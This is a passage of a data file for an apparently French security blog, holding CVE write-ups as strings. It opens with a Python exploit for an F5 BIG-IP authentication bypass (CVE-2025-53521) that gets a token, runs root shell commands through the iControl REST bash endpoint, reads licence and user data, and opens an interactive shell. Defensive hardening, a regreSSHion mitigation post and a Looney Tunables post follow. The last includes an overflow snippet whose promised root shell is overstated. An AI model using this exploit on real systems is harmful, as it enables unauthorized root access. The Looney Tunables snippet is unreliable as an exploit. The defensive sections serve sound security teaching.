    def __init__(self, target):
        self.target  = target.rstrip('/')
        self.session = requests.Session()
        self.session.verify = False
        self.token   = None

    #  Phase 1 : Fingerprinting ─
    def fingerprint(self):
        print(f"[*] Probing {self.target} ...")
        try:
            r = self.session.get(f"{self.target}/tmui/login.jsp", timeout=5)
            if 'BIG-IP' in r.text or 'F5' in r.text:
                print(f"[+] BIG-IP APM portal detected")
            # Unauthenticated version leak (common misconfiguration)
            r2 = self.session.get(f"{self.target}/mgmt/tm/sys/version", timeout=5)
            if r2.status_code == 200:
                entries = r2.json().get('entries', {})
                for k in entries:
                    stats = entries[k]['nestedStats']['entries']
                    ver   = stats.get('Version', {}).get('description', '?')
                    build = stats.get('Build',   {}).get('description', '?')
                    print(f"[+] Version : {ver}  Build : {build}")
                    return ver
        except Exception as e:
            print(f"[-] Fingerprint error: {e}")
        return None

    #  Phase 2 : Authentication bypass (CVE-2025-53521) 
    def bypass_auth(self):
        """
        The flaw is in the APM policy endpoint: a malformed authentication
        request causes the httpd process to forward its own privileges to
        the iControl REST API, granting access as 'local/f5hubblelcdadmin'
        (internal BIG-IP service account observed in all confirmed IoCs).
        """
        print("[*] Attempting authentication bypass ...")
        headers = {'Content-Type': 'application/json'}
        payload = {
            'username': 'f5hubblelcdadmin',
            'password': '',
            'loginReference': {
                'link': 'http://localhost:8100/mgmt/shared/authz/tokens'
            }
        }
        try:
            r = self.session.post(
                f"{self.target}/mgmt/shared/authn/login",
                json=payload, headers=headers, timeout=10
            )
            if r.status_code == 200:
                self.token = r.json().get('token', {}).get('token')
                if self.token:
                    print(f"[+] Bypass OK — token: {self.token[:24]}...")
                    return True
            print(f"[-] Bypass failed (HTTP {r.status_code})")
        except Exception as e:
            print(f"[-] Bypass error: {e}")
        return False

    #  Phase 3 : RCE via iControl REST ─
    def rce(self, cmd):
        """Execute shell command via /mgmt/tm/util/bash (requires token)."""
        if not self.token:
            print("[-] No auth token. Run bypass_auth() first.")
            return None
        headers = {
            'Content-Type': 'application/json',
            'X-F5-Auth-Token': self.token,
        }
        payload = {'command': 'run', 'utilCmdArgs': f"-c '{cmd}'"}
        try:
            r = self.session.post(
                f"{self.target}/mgmt/tm/util/bash",
                json=payload, headers=headers, timeout=15
            )
            if r.status_code == 200:
                return r.json().get('commandResult', '')
        except Exception as e:
            print(f"[-] RCE error: {e}")
        return None

    #  Phase 4 : Post-exploitation 
    def post_exploit(self):
        print("[*] Running post-exploitation commands ...")
        commands = {
            'identity':  'id && whoami',
            'hostname':  'hostname && uname -a',
            'selinux':   'getenforce',
            'license':   'cat /config/bigip.license 2>/dev/null | head -4',
            'users':     'tmsh list auth user 2>/dev/null | head -20',
            'ioc_check': 'ls -la /run/bigtlog.pipe /run/bigstart.ltm 2>/dev/null || echo "IoC files absent"',
        }
        for label, cmd in commands.items():
            out = self.rce(cmd)
            if out:
                print(f"\n  [{label}]")
                print(f"  {out.strip()[:200]}")

    #  Interactive shell 
    def interactive(self):
        print("\n[*] Interactive shell (type 'exit' to quit)\n")
        while True:
            try:
                cmd = input("bigip# ").strip()
                if cmd in ('exit', 'quit'):
                    break
                if cmd:
                    out = self.rce(cmd)
                    print(out if out else "(no output)")
            except KeyboardInterrupt:
                break


if __name__ == '__main__':
    if len(sys.argv) < 2:
        print(f"Usage: python3 {sys.argv[0]} https://<bigip-target>")
        print("Example: python3 poc.py https://192.168.1.100")
        sys.exit(1)

    e = BigIPExploit(sys.argv[1])
    ver = e.fingerprint()
    if e.bypass_auth():
        e.post_exploit()
        e.interactive()
    else:
        print("[-] Target does not appear vulnerable or bypass failed.")
\`\`\`

### Explication du flux d'exploitation

- **fingerprint()** tente d'accéder à \`/mgmt/tm/sys/version\` sans authentification — une mauvaise configuration fréquente expose la version. Si ça échoue, la détection par \`/tmui/login.jsp\` confirme la présence du portail APM.
- **bypass_auth()** exploite le défaut CWE-287 : le endpoint APM traite la requête d'authentification sans valider correctement les credentials, propageant les droits du processus \`httpd\` vers l'API REST interne.
- **rce()** appelle \`/mgmt/tm/util/bash\` avec le token obtenu — cet endpoint BIG-IP permet l'exécution de commandes shell arbitraires et tourne en \`root\`.
- **post_exploit()** collecte les informations système documentées dans les compromissions réelles (identité, licence, utilisateurs, état SELinux, présence des IoC files).

## Défense en profondeur

### 1 — Patch (priorité absolue)

\`\`\`bash
# Vérifier la version courante
tmsh show sys version

# Versions corrigées :
# 15.1.x -> 15.1.10.8+
# 16.1.x -> 16.1.6.1+
# 17.1.x -> 17.1.3+
# 17.5.x -> 17.5.1.3+

# Télécharger le patch depuis le portail F5 (compte requis)
# https://my.f5.com/manage/s/article/K000156741
\`\`\`

### 2 — Isolation réseau de l'interface de gestion

La règle la plus efficace : **l'interface de management BIG-IP ne doit jamais être exposée sur internet.**

\`\`\`bash
# Restreindre l'accès à l'interface de gestion (Management IP)
# via les ACL BIG-IP - autoriser uniquement les IP d'administration
tmsh modify sys db ui.advisory.enabled value true

# Créer une ACL restrictive
tmsh create net self-allow defaults none
tmsh modify sys db ui.system.preferences.advancedselection value advanced

# Vérifier les services exposés
tmsh list net self allow-service
\`\`\`

\`\`\`bash
# Côté pare-feu réseau : bloquer l'accès externe aux ports de gestion
# Ports à restreindre : 443 (TMUI), 8443 (iControl), 22 (SSH)
# Autoriser uniquement le bastion d'administration
iptables -I INPUT -p tcp --dport 443 -s <BASTION_IP> -j ACCEPT
iptables -I INPUT -p tcp --dport 443 -j DROP
\`\`\`

### 3 — Désactiver l'API iControl REST si non utilisée

\`\`\`bash
# Désactiver l'accès REST depuis l'extérieur
tmsh modify sys db ui.advisory.enabled value false

# Vérifier et désactiver les services iControl inutiles
tmsh list sys icontrol-soap
tmsh modify sys icontrolsoap { auth-type basic-auth }

# Limiter les utilisateurs autorisés à appeler /mgmt/tm/util/bash
# (endpoint dangereux à restreindre)
\`\`\`

### 4 — Surveillance et détection

\`\`\`bash
# Règle de détection — appels suspects à /mgmt/tm/util/bash
tail -f /var/log/restjavad-audit.0.log | grep -E 'util/bash|f5hubble'

# Script de surveillance en temps réel
watch -n 30 'ls -la /run/bigtlog.pipe /run/bigstart.ltm 2>/dev/null && echo COMPROMIS'

# Alerte sur modification de binaires critiques
auditctl -w /usr/sbin/httpd -p wa -k httpd_integrity
auditctl -w /usr/bin/umount -p wa -k umount_integrity
\`\`\`

### 5 — Maintenir SELinux en mode enforcing

\`\`\`bash
# Vérifier l'état de SELinux
getenforce
# Doit retourner "Enforcing"

# Si désactivé, réactiver immédiatement
setenforce 1

# Rendre permanent (fichier de config)
sed -i 's/SELINUX=permissive/SELINUX=enforcing/' /etc/selinux/config
sed -i 's/SELINUX=disabled/SELINUX=enforcing/' /etc/selinux/config

# Monitorer les changements d'état SELinux
auditctl -a always,exit -F arch=b64 -S all -F key=selinux_change
\`\`\`

### 6 — Vérification d'intégrité régulière

\`\`\`bash
# Planifier une vérification d'intégrité quotidienne
echo '0 6 * * * root sys-eicheck >> /var/log/eicheck.log 2>&1' >> /etc/crontab

# Baseline des condensats des binaires critiques
sha256sum /usr/sbin/httpd /usr/bin/umount > /root/binaries_baseline.sha256

# Vérification quotidienne automatique
cat > /usr/local/bin/check_integrity.sh << 'EOF'
#!/bin/bash
sha256sum -c /root/binaries_baseline.sha256 || \
  logger -p auth.crit "ALERTE: binaire critique modifié sur $(hostname)"
EOF
chmod +x /usr/local/bin/check_integrity.sh
\`\`\`

### 7 — Plan de réponse à incident

Si une compromission est confirmée :

- **Ne pas patcher directement** — préserver les preuves forensiques
- Isoler l'appliance du réseau (couper les interfaces sauf management)
- Capturer l'état système : \`lsof -n\`, \`ps auxf\`, \`netstat -antp\`, \`ss -antp\`
- Copier les logs avant extinction : \`/var/log/restjavad-audit.*\`, \`/var/log/auditd/\`
- Réinstaller l'appliance depuis une image propre (ne pas faire confiance au système compromis)
- Révoquer tous les certificats et credentials exposés sur l'appliance
- Suivre la procédure F5 K11438344

## Solution — Correctifs officiels

Se référer au bulletin F5 K000156741 pour la procédure de mise à jour complète.

> **Attention :** Si une compromission est détectée, ne pas appliquer le correctif directement. Isoler l'appliance, préserver les logs, et suivre la procédure de réponse à incident F5 (K11438344).

## Références

- Alerte CERT-FR : https://www.cert.ssi.gouv.fr/alerte/CERTFR-2026-ALE-004/
- Bulletin F5 K000156741 : https://my.f5.com/manage/s/article/K000156741
- Marqueurs de compromission F5 : https://my.f5.com/manage/s/article/K000160486
- Avis CERT-FR CERTFR-2025-AVI-0886 : https://www.cert.ssi.gouv.fr/avis/CERTFR-2025-AVI-0886/
- Réponse à incident BIG-IP : https://my.f5.com/manage/s/article/K11438344
- Référence CVE : https://www.cve.org/CVERecord?id=CVE-2025-53521`,
      en: EN_F5,
    },
  },

  //  CVE-2024-6387 — regreSSHion ─
  {
    id: 'cve-2024-6387-reggresshion',
    title: {
      fr: 'CVE-2024-6387 — regreSSHion : RCE non authentifié dans OpenSSH',
      en: 'CVE-2024-6387 — regreSSHion: unauthenticated RCE in OpenSSH',
    },
    category: 'CVE',
    cveId: 'CVE-2024-6387',
    cvssScore: 8.1,
    cweId: 'CWE-364',
    affectedProduct: 'OpenSSH',
    date: '2024-07-10',
    readTime: 12,
    tags: ['RCE', 'OpenSSH', 'Race Condition', 'Linux', 'GLIBC'],
    coverGradient: 'linear-gradient(135deg, rgba(255,62,62,0.18) 0%, rgba(154,77,255,0.08) 100%)',
    sourceUrl: 'https://nvd.nist.gov/vuln/detail/CVE-2024-6387',
    excerpt: {
      fr: 'regreSSHion est une vulnérabilité critique de type race condition dans le handler de signal SIGALRM d\'OpenSSH, permettant une exécution de code à distance non authentifiée sur des systèmes Linux x64 avec glibc.',
      en: 'regreSSHion is a critical race-condition vulnerability in OpenSSH\'s SIGALRM signal handler, allowing unauthenticated remote code execution on Linux x64 systems running glibc.',
    },
    content: {
      fr: `## Présentation

CVE-2024-6387, baptisée **regreSSHion** par Qualys, est une vulnérabilité critique (CVSS 8.1) affectant OpenSSH versions 8.5p1 à 9.7p1 sur Linux/glibc. Elle permet à un attaquant non authentifié d'obtenir un shell root via une **race condition** dans le handler du signal **SIGALRM**.

Il s'agit d'une régression de CVE-2006-5051, corrigée en 2006, réintroduite dans OpenSSH 8.5p1 en octobre 2020.

## Vecteur d'attaque

### Le mécanisme de LoginGraceTime

OpenSSH possède un timer de grâce (\`LoginGraceTime\`, défaut : 120s). Si l'authentification n'est pas terminée dans ce délai, le serveur envoie **SIGALRM** au processus enfant.

\`\`\`c
/* sshd.c - handler SIGALRM */
static void grace_alarm_handler(int sig) {
    /* ... */
    cleanup_exit(255);  // appelle des fonctions non async-signal-safe !
}
\`\`\`

\`cleanup_exit()\` appelle \`syslog()\`, \`malloc()\`, \`free()\` — fonctions **non async-signal-safe** (POSIX). Si le signal arrive pendant qu'un autre appel malloc/free est en cours, le heap est dans un état incohérent.

### Exploitation (race condition)

Un attaquant exploite cette race en :

- Ouvrant des milliers de connexions SSH
- Attendant le timeout SIGALRM
- Corrompant le heap de l'allocateur glibc (ptmalloc2)
- Redirigeant le flux d'exécution via des techniques FSOP (File Structure Oriented Programming)

\`\`\`bash
# Vérifier la version vulnérable
ssh -V
# OpenSSH_8.9p1 Ubuntu-3ubuntu0.6 -> vulnérable

# Scanner un réseau (usage légal uniquement)
nmap -p 22 --script ssh-auth-methods <target>
\`\`\`

### Probabilité d'exploitation

L'exploitation est probabiliste (~10 000 tentatives en moyenne sur x64 avec ASLR). Un PoC fonctionnel a été publié par Qualys sur des systèmes 32 bits. L'exploitation fiable sur x64 reste complexe mais démontrée.

## Systèmes affectés

- OpenSSH 8.5p1 <= version < 9.8p1
- Linux avec glibc (ptmalloc2)
- OpenBSD **non affecté** (autre allocateur mémoire)
- OpenSSH < 4.4p1 également vulnérable (CVE-2006-5051 original)

## Mitigation

### Patch immédiat

\`\`\`bash
# Debian/Ubuntu
sudo apt update && sudo apt upgrade openssh-server

# RHEL/CentOS
sudo dnf update openssh-server

# Vérifier la version après patch
sshd -V
# OpenSSH_9.8p1 -> corrigé
\`\`\`

### Mitigation temporaire (si patch impossible)

\`\`\`bash
# /etc/ssh/sshd_config
LoginGraceTime 0   # Désactive le timer -> bloque l'exploitation
# OU
MaxStartups 10:30:100  # Limite les connexions simultanées

sudo systemctl reload sshd
\`\`\`

### Détection

\`\`\`bash
# Chercher des tentatives d'exploitation dans les logs
grep "Disconnected from" /var/log/auth.log | awk '{print $NF}' | sort | uniq -c | sort -rn | head

# Connexions rapides et massives depuis la même IP = indicateur
\`\`\`

## Conclusion

regreSSHion illustre parfaitement le danger des **régressions de sécurité** dans des logiciels critiques. La vulnérabilité avait été identifiée et corrigée en 2006, mais la correction fut perdue lors d'un refactoring 14 ans plus tard.

## Références

- NVD: https://nvd.nist.gov/vuln/detail/CVE-2024-6387
- Qualys Blog: https://blog.qualys.com/vulnerabilities-threat-research/2024/07/01/regresshion-remote-unauthenticated-code-execution-vulnerability-in-openssh-server
- GitHub Advisory: https://github.com/advisories/GHSA-6fp7-3c57-5792`,
      en: EN_SSH,
    },
  },

  //  CVE-2023-4911 — Looney Tunables ─
  {
    id: 'cve-2023-4911-looney-tunables',
    title: {
      fr: 'CVE-2023-4911 — Looney Tunables : Privesc via Buffer Overflow dans glibc',
      en: 'CVE-2023-4911 — Looney Tunables: privesc via a glibc buffer overflow',
    },
    category: 'CVE',
    cveId: 'CVE-2023-4911',
    cvssScore: 7.8,
    cweId: 'CWE-122',
    affectedProduct: 'GNU C Library (glibc)',
    date: '2024-01-20',
    readTime: 10,
    tags: ['Privesc', 'glibc', 'Buffer Overflow', 'Linux', 'SUID'],
    coverGradient: 'linear-gradient(135deg, rgba(255,62,62,0.15) 0%, rgba(255,214,0,0.08) 100%)',
    sourceUrl: 'https://nvd.nist.gov/vuln/detail/CVE-2023-4911',
    excerpt: {
      fr: 'Un buffer overflow dans le traitement de la variable d\'environnement GLIBC_TUNABLES permet à un utilisateur local d\'élever ses privilèges jusqu\'à root sur la quasi-totalité des distributions Linux modernes.',
      en: 'A buffer overflow in the handling of the GLIBC_TUNABLES environment variable lets a local user escalate to root on nearly every modern Linux distribution.',
    },
    content: {
      fr: `## Présentation

CVE-2023-4911, surnommée **Looney Tunables**, est un buffer overflow dans le **dynamic linker** de la glibc (\`ld.so\`), introduit en glibc 2.34. Elle permet à tout utilisateur local d'obtenir les **privilèges root** en exploitant les binaires SUID présents sur le système.

CVSS Score : **7.8** (High) — impact local mais extrêmement fiable.

## Analyse technique

### La variable GLIBC_TUNABLES

\`GLIBC_TUNABLES\` est une variable d'environnement permettant de configurer des paramètres internes de la glibc au runtime :

\`\`\`bash
GLIBC_TUNABLES=glibc.malloc.mmap_threshold=4096 ./mon_programme
\`\`\`

Le linker (\`ld.so\`) parse cette variable **avant** d'exécuter le programme, y compris pour les binaires **SUID**.

### Le buffer overflow

La fonction \`parse_tunables()\` dans \`elf/dl-tunables.c\` ne valide pas correctement la taille des données copiées sur le stack :

\`\`\`c
/* glibc/elf/dl-tunables.c - version vulnérable */
static void
parse_tunables (char *tunestr, char *valstring)
{
  /* ... copie sans vérification de longueur ... */
  char *value = valstring;
  // -> buffer overflow sur le stack du linker
}
\`\`\`

### Exploitation

\`\`\`bash
# PoC minimal (Fedora 37, Ubuntu 22.04, Debian 12)
# Utilise le binaire SUID /usr/bin/su

python3 -c "
import os, sys

# Payload qui écrase le return address du linker
payload = b'GLIBC_TUNABLES=glibc.malloc.mmap_threshold=' + b'A' * 2000

os.environ.clear()
os.execve('/usr/bin/su', ['su'], {
    'GLIBC_TUNABLES': payload.decode()
})
"

# Résultat attendu : shell root
\`\`\`

L'exploitation complète utilise des **ROP chains** pour bypass NX/ASLR via des gadgets dans ld.so lui-même, dont l'adresse est connue (ASLR ne s'applique pas au linker de la même façon pour les SUID).

## Systèmes affectés

- glibc >= 2.34 (introduit octobre 2021)
- Fedora 37 & 38, Ubuntu 22.04 & 23.04, Debian 12
- **Alpine Linux non affecté** (utilise musl libc)

\`\`\`bash
# Vérifier sa version glibc
ldd --version
# glibc 2.35 -> vulnérable
\`\`\`

## Mitigation

\`\`\`bash
# Debian/Ubuntu
sudo apt update && sudo apt upgrade libc6

# RHEL/Fedora
sudo dnf update glibc

# Vérifier le patch
ldd --version
# glibc 2.38-4 -> corrigé

# Mitigation temporaire : désactiver SUID (non recommandé en production)
# find / -perm -4000 -exec chmod u-s {} \\;
\`\`\`

## Détection

\`\`\`bash
# Surveiller les appels à execve avec GLIBC_TUNABLES anormal
sudo ausearch -k execve | grep GLIBC_TUNABLES

# Audit rule
sudo auditctl -a always,exit -F arch=b64 -S execve -k glibc_tunables
\`\`\`

## Conclusion

Looney Tunables est remarquable car elle affecte **le linker dynamique lui-même**, composant présent sur toutes les distributions utilisant glibc. L'exploitation est fiable et un PoC public fonctionnel existe depuis octobre 2023.

## Références

- NVD: https://nvd.nist.gov/vuln/detail/CVE-2023-4911
- Qualys Research: https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so
- Patch glibc: https://sourceware.org/git/?p=glibc.git;a=commitdiff;h=1056e5b4c3f2d90ed2b4a55f96add28da2f4c8fa`,
      en: EN_GLIBC,
    },
  },

  //  CTF placeholder
  {
    id: 'ctf-template-001',
    title: {
      fr: 'Write-Up CTF — À venir',
      en: 'CTF write-up — coming soon',
    },
    category: 'CTF',
    date: '2025-05-01',
    readTime: 8,
    difficulty: 'Medium',
    platform: 'HackTheBox',
    tags: ['Web', 'SQLi', 'Privesc'],
    coverGradient: 'linear-gradient(135deg, rgba(0,229,255,0.15) 0%, rgba(154,77,255,0.08) 100%)',
    excerpt: {
      fr: 'Template pour mes prochains write-ups CTF. Envoie-moi le contenu (machine name, steps, flags) et je publie l\'article ici.',
      en: 'A template for my next CTF write-ups. Send me the content (machine name, steps, flags) and I publish the article here.',
    },
    content: {
      fr: `## Introduction

Ce post est un template prêt à être rempli avec ton prochain write-up CTF.

Pour publier un write-up, envoie-moi :

- **Nom de la machine / challenge**
- **Plateforme** (HackTheBox, TryHackMe, pwn.college, Root-Me…)
- **Catégorie et difficulté**
- **Tes étapes** : reconnaissance, exploitation, privesc
- **Les commandes utilisées**

## Étape 1 — Reconnaissance

\`\`\`bash
nmap -sC -sV -oA scan <IP>
\`\`\`

Contenu à venir.

## Étape 2 — Exploitation initiale

Contenu à venir.

## Étape 3 — Élévation de privilèges

Contenu à venir.

## Flags

- **User flag :** \`HTB{...}\`
- **Root flag :** \`HTB{...}\`

## Conclusion

Contenu à venir.`,
      en: EN_CTF,
    },
  },

]
// 

export const ALL_CATEGORIES: PostCategory[] = ['CVE', 'CTF', 'Tools', 'Notes', 'Writeup']

export function formatDate(iso: string, lang: 'fr' | 'en' = 'fr'): string {
  return new Date(iso).toLocaleDateString(lang === 'en' ? 'en-GB' : 'fr-FR', {
    day: 'numeric',
    month: 'long',
    year: 'numeric',
  })
}
